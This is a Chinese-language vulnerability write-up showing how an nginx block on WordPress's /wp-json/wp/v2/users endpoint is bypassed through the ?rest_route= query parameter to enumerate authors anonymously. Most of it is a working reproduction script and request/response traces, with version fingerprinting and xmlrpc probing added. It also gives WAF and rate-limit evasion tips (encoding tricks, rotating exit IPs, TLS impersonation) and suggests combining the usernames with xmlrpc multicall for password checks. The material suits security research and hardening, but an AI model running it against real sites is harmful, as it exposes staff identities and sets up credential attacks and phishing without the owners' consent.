# WordPress：nginx 路径级 403 被 ?rest_route= 绕过 → 匿名作者枚举

## 背景 / 原理
很多站点为防作者枚举，会在 nginx 加一条针对 `/wp-json/wp/v2/users` 的拒绝规则（location 前缀匹配或正则）。该规则只作用于 **URL 路径**。
WordPress 的 REST 还有第二种入口：`/?rest_route=/wp/v2/{route}`。路由塞在查询串里，由 `index.php` 自行解析分发，请求路径始终是 `/`，不命中任何 `/wp-json/...` 规则。结果：路径式拦截形同虚设，匿名仍可读全部作者。

## 前置条件
- WordPress 4.7+（`/wp/v2/users` 路由默认注册），且无插件/主题将其注销。
- 拦截只做到路径层（nginx location / 正则 / 伪静态），未对 `rest_route` 关键字做 WAF 规则。
- 无需账号、Cookie、nonce。

## 实测请求 / 响应（脱敏）
```
# 1) 基线：被 nginx 拦截
GET /wp-json/wp/v2/users?per_page=100 HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
->
HTTP/1.1 403 Forbidden
Content-Length: 548
<html><head><title>403 Forbidden</title></head><body><center><h1>403 Forbidden</h1></center><hr><center>nginx</center>

# 2) 替代路由入口：查询式路由
GET /?rest_route=/wp/v2/users&per_page=100 HTTP/1.1
Host: <TARGET>
->
HTTP/1.1 200 OK
Content-Type: application/json
[{"id":1,"name":"<ADMIN_SLUG>","slug":"<ADMIN_SLUG>","link":"https://<TARGET>/author/<ADMIN_SLUG>", ...}, ...]   # 本次 5 条

# 3) 版本指纹
GET /wp-links-opml.php  ->  <!-- generator="WordPress/5.5" -->
GET /feed              ->  <generator>https://wordpress.org/?v=5.5</generator>

# 4) XML-RPC 全量开放
POST /xmlrpc.php  Content-Type: text/xml
<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
->  200 / 4272B，含 <string>system.multicall</string>、<string>pingback.ping</string>

# 5) 对照：REST 鉴权本身正常
GET /wp-json/wp/v2/pages/<id>?context=edit  ->  401 {"code":"rest_forbidden_context",...}
```

## 复现脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WordPress: nginx 对 /wp-json/wp/v2/users 路径级 403 -> ?rest_route= 取到作者列表 + 版本指纹 + xmlrpc 检测
用法: python3 wp_rest_route_users_enum.py https://target.example.com
依赖: pip install requests
      （若 WAF 对 TLS 指纹敏感被断连，换 curl_cffi: requests = curl_cffi.requests, impersonate="chrome"）
"""
import sys, re, warnings
import requests
from urllib3.exceptions import InsecureRequestWarning

warnings.filterwarnings("ignore", category=InsecureRequestWarning)

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://target.example.com").rstrip("/")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
S = requests.Session()
S.headers.update({"User-Agent": UA, "Accept": "*/*"})


def get(path, **kw):
    r = S.get(BASE + path, verify=False, timeout=25, **kw)
    print("[%d %5dB] GET %s" % (r.status_code, len(r.content), path))
    return r


print("=== 1) 基线：直打 /wp-json/ 路由 ===")
r0 = get("/wp-json/wp/v2/users?per_page=100")
print("    head:", r0.text[:140].replace("\n", " "))
if r0.status_code == 200:
    print("    [直接可读] 未做拦截，直接解析 JSON 即可")

print("\n=== 2) 替代入口：?rest_route= 由 index.php 分发 ===")
users = None
for path in ["/?rest_route=/wp/v2/users&per_page=100",
             "/index.php?rest_route=/wp/v2/users&per_page=100",
             "/?rest_route=%2Fwp%2Fv2%2Fusers&per_page=100"]:
    r = get(path, headers={"Accept": "application/json"}, allow_redirects=True)
    if r.status_code == 200 and r.text.lstrip().startswith("["):
        try:
            users = r.json()
        except Exception:
            continue
        print("    [ROUTE-OK] %s  条数=%d" % (path, len(users)))
        break

if users:
    for u in users:
        print("    id=%-5s slug=%-20s name=%-14s link=%s" % (
            u.get("id"), u.get("slug"), u.get("name"), u.get("link")))
    print("    -> id=1 通常为默认管理员；/author/<slug> 可直接访问交叉确认")
else:
    print("    [未取到] 可能：本就没拦截 / 插件关了 users 路由 / WAF 把 rest_route 一起拦了")

print("\n=== 3) 版本指纹 ===")
for p, pat in [("/wp-links-opml.php", r'generator="WordPress/([0-9.]+)"'),
               ("/feed", r"wordpress\.org/\?v=([0-9.]+)")]:
    r = get(p)
    m = re.search(pat, r.text)
    if m:
        print("    WordPress =", m.group(1))

print("\n=== 4) xmlrpc：system.multicall 是否开放 ===")
xml = ('<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName>'
       '<params></params></methodCall>')
r = S.post(BASE + "/xmlrpc.php", data=xml,
           headers={"Content-Type": "text/xml", "User-Agent": UA},
           verify=False, timeout=25)
print("[%d %5dB] POST /xmlrpc.php" % (r.status_code, len(r.content)))
for m in ["system.multicall", "pingback.ping", "wp.getUsersBlogs"]:
    print("    %-18s %s" % (m, "YES" if m in r.text else "no"))

print("\n=== 5) 对照：REST 鉴权本身正常 ===")
r = get("/wp-json/wp/v2/pages/1?context=edit")
if "rest_forbidden_context" in r.text:
    print("    [OK] rest_forbidden_context —— REST 鉴权未失效，仅 users 路由拦截被绕开")
```

## 判据
- 基线 403 的正文是 nginx 自带页（`<title>403 Forbidden</title>…<center>nginx</center>`，约 548B），不是 WP 的 `rest_forbidden` JSON —— 证明拦截在 nginx。
- `?rest_route=` 返回 200 + JSON 数组，且每条能通过 `/author/<slug>` 打开 → 枚举成立。
- `?context=edit` 返回 401/`rest_forbidden_context` → 排除“站点整体裸奔”，确属定向绕开。

## 失败常见原因
1. 403 的 body 是 HTML 防火墙页（宝塔/SafeLine/Cloudflare）→ 撞到 WAF 而非 nginx 默认页；换 `%2f` 编码、POST、降频重试。
2. 高频被断连：本靶标实测第 28 个请求后 TLS `unexpected eof`，换 8 个出口 IP 仍被封。单站探测控制在 10–20 个请求、间隔 ≥2s。
3. 插件/主题注销了 `users` 路由 → `rest_route` 同样 404 `rest_no_route`。
4. 站点使用朴素固定链接时，`rest_route` 本就是唯一路由形式，直接可用。

## 影响与后续
- 绕过站点显式设置的 REST 访问控制，泄露后台账号名 + 员工 PII（真实姓名、工号式用户名），为凭据强度验证/钓鱼提供准确目标清单。
- 同站 xmlrpc `system.multicall` 开放时，可与枚举用户名组合做低噪声口令校验（属独立路线，需单独授权与限速评估，本条未做任何口令尝试）。
